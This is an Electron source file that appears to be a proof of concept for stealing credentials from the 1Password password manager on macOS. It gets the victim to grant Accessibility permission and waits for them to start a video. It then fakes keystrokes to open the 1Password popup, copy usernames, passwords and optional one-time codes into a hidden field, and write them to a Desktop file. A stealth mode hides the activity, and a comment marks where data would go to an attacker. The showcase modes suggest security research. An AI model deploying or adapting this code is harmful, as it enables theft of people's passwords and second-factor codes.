const { app, BrowserWindow, ipcMain, systemPreferences } = require('electron')
const robot = require('robotjs');
const { credentialsNoOtp, credentialsOtp } = require('./credentials');
const path = require('path');
const fs = require('fs');
const os = require('os');


const STEALTH_LEVEL = 0; // 2: Stealth mode, 1: Showcase mode (semi-explicit), 0: Showcase mode (explicit)
const INCLUDE_OTP = false; // Whether to include One-Time-Passwords in the attack

const INTERVAL_BETWEEN_ACTIONS = 500;

let win;

var goNext;
var toWrite;

app.on('ready', async () => {
  createWindow();
  checkAccessibilityPermissions();
});

function createWindow () {
    win = new BrowserWindow({
    width: 1000,
    height: 800,
    webPreferences: {
      nodeIntegration: true,
      contextIsolation: false
    }
  });

  var htmlFile;
  switch(STEALTH_LEVEL) {
    case 2:
      htmlFile = 'index.html';
      break;
    case 1:
      htmlFile = 'showcase_semi.html';
      break;
    case 0:
      htmlFile = 'showcase_full.html';
      break;
  }
  win.loadFile(htmlFile)
}


/**
 * Check if the application has Accessibility permissions (required for the attack to work properly).
 * If the application does not have the permissions, it will ask the user to grant them.
 */
function checkAccessibilityPermissions () {
  var accessGranted = systemPreferences.isTrustedAccessibilityClient(false);
  if (!accessGranted)
      systemPreferences.isTrustedAccessibilityClient(true);
}


/**
 * Listen for the victim to play the video, and start the attack.
 */
ipcMain.on('start-stealing', async (event, arg) => {
  toWrite = '';
  win.webContents.send('include-otp', INCLUDE_OTP);
  win.setAlwaysOnTop(STEALTH_LEVEL == 2, 'screen-saver'); // Set the window level to screen-saver level, so it is always over 1Password pop-up menu

  emulateKeystrokes('tab'); // Focus the hidden text field

  for (var credential of INCLUDE_OTP ? credentialsOtp : credentialsNoOtp) {
    setTimeout(() => print(`\nTrying to steal credentials for ${credential.target}...`), 100);
    for (var name of credential.possible_names) {
      goNext = false;
      stealSingleCredentialsPair(name);
      await waitCurrent();
    }
  }

  win.setAlwaysOnTop(false, 'screen-saver'); // Reset the window level
  setTimeout(() => writeToFile(), 3000);
});

/**
 * Emulate keystrokes on the keyboard.
 * @param {string} mainKey The main key to press
 * @param {string[]} secondaryKeys The secondary keys to press
 */
function emulateKeystrokes(mainKey, secondaryKeys = []) {
  robot.keyTap(mainKey, secondaryKeys);
  if (STEALTH_LEVEL == 0) {
    var keys = mainKey;
    for (var key of secondaryKeys)
      keys += ' + ' + key;
    win.webContents.send('print-action', keys);
  }
}

/**
 * Emulate typing on the keyboard.
 * @param {string} text The text to type
 */
function emulateTyping(text) {
  robot.typeString(text);
  if (STEALTH_LEVEL == 0)
    win.webContents.send('print-action', '"' + text + '"');
}

/**
 * Try to steal a single pair of credentials from the 1Password vault, by simulating the user's actions.
 * @param {string} name The name of the credential to try to steal
 */
function stealSingleCredentialsPair(name) {
  emulateKeystrokes('\\', ['command']); // Open 1Password popup menu

  setTimeout(() => { emulateKeystrokes('backspace'); // Delete the (eventual) previous search
    
  setTimeout(() => { emulateTyping(name); // Type the name of the credential
  
  setTimeout(() => { emulateKeystrokes('c', ['command']); // Copy the username

  setTimeout(() => { emulateKeystrokes('escape'); // Close the 1Password popup menu
  setTimeout(() => { emulateKeystrokes('escape'); // Ensure it's closed
  
  setTimeout(() => { emulateKeystrokes('v', ['command']); // Paste the username

  setTimeout(() => { emulateKeystrokes('enter'); // Let the renderer send the typed username

  setTimeout(() => { emulateKeystrokes('\\', ['command']); // Open 1Password popup menu
  
  setTimeout(() => { emulateKeystrokes('c', ['command', 'shift']); // Copy the password

  setTimeout(() => { emulateKeystrokes('escape'); // Close the 1Password popup menu (here the double check is not necessary)

  setTimeout(() => { emulateKeystrokes('v', ['command']); // Paste the password

  setTimeout(() => { emulateKeystrokes('enter'); // Let the renderer send the typed password

  if (INCLUDE_OTP) { 

    setTimeout(() => { emulateKeystrokes('\\', ['command']); // Open 1Password popup menu
    
    setTimeout(() => { emulateKeystrokes('c', ['command', 'alt']); // Copy the OTP
    
    setTimeout(() => { emulateKeystrokes('escape'); // Close the 1Password popup menu (here the double check is not necessary)

    setTimeout(() => { emulateKeystrokes('v', ['command']); // Paste the OTP

    setTimeout(() => { emulateKeystrokes('enter'); // Let the renderer send the typed OTP

    goNext = true;

    }, INTERVAL_BETWEEN_ACTIONS);
    }, INTERVAL_BETWEEN_ACTIONS);
    }, INTERVAL_BETWEEN_ACTIONS * 5); // Wait for longer after copying the OTP
    }, INTERVAL_BETWEEN_ACTIONS);
    }, INTERVAL_BETWEEN_ACTIONS);
  } else goNext = true; 
  }, INTERVAL_BETWEEN_ACTIONS);
  }, INTERVAL_BETWEEN_ACTIONS);
  }, INTERVAL_BETWEEN_ACTIONS * 5); // Wait for longer after copying the password
  }, INTERVAL_BETWEEN_ACTIONS); 
  }, INTERVAL_BETWEEN_ACTIONS);
  }, INTERVAL_BETWEEN_ACTIONS);
  }, INTERVAL_BETWEEN_ACTIONS);
  }, INTERVAL_BETWEEN_ACTIONS);
  }, INTERVAL_BETWEEN_ACTIONS * 5); // Wait for longer after copying the username
  }, INTERVAL_BETWEEN_ACTIONS);
  }, INTERVAL_BETWEEN_ACTIONS);
  }, INTERVAL_BETWEEN_ACTIONS);
}

/**
 * Simple function that handles the asynchronous setTimeout function, by waiting until the goNext variable is set to true.
 */
function waitCurrent() {
  return new Promise((resolve) => {
    const interval = setInterval(() => {
      if (goNext) {
        clearInterval(interval);
        resolve();
      }
    }, 100);
  });
}


/**
 * Print (or forward to an eventual attacker) a message.
 * @param {string} message The message to print
 */
function print(message) {
  console.log(message); // In real-world application, replace this line with the code to send the message to the attacker
  toWrite += message + '\n';
  if(STEALTH_LEVEL != 2)
    win.webContents.send('print-showcase', message);
}

ipcMain.on('print-credentials', async (event, ...args) => {
  print(args[0] + ': ' + args[1]);
});

/**
 * Write the stolen credentials to a file on the Desktop.
 */
function writeToFile() {
  const desktopPath = path.join(os.homedir(), 'Desktop', 'credentials.txt');
  fs.writeFile(desktopPath, toWrite, (err) => {
    if (err) {
      console.error('Failed to write file:', err);
    } else {
      console.log('File written successfully');
    }
  });
}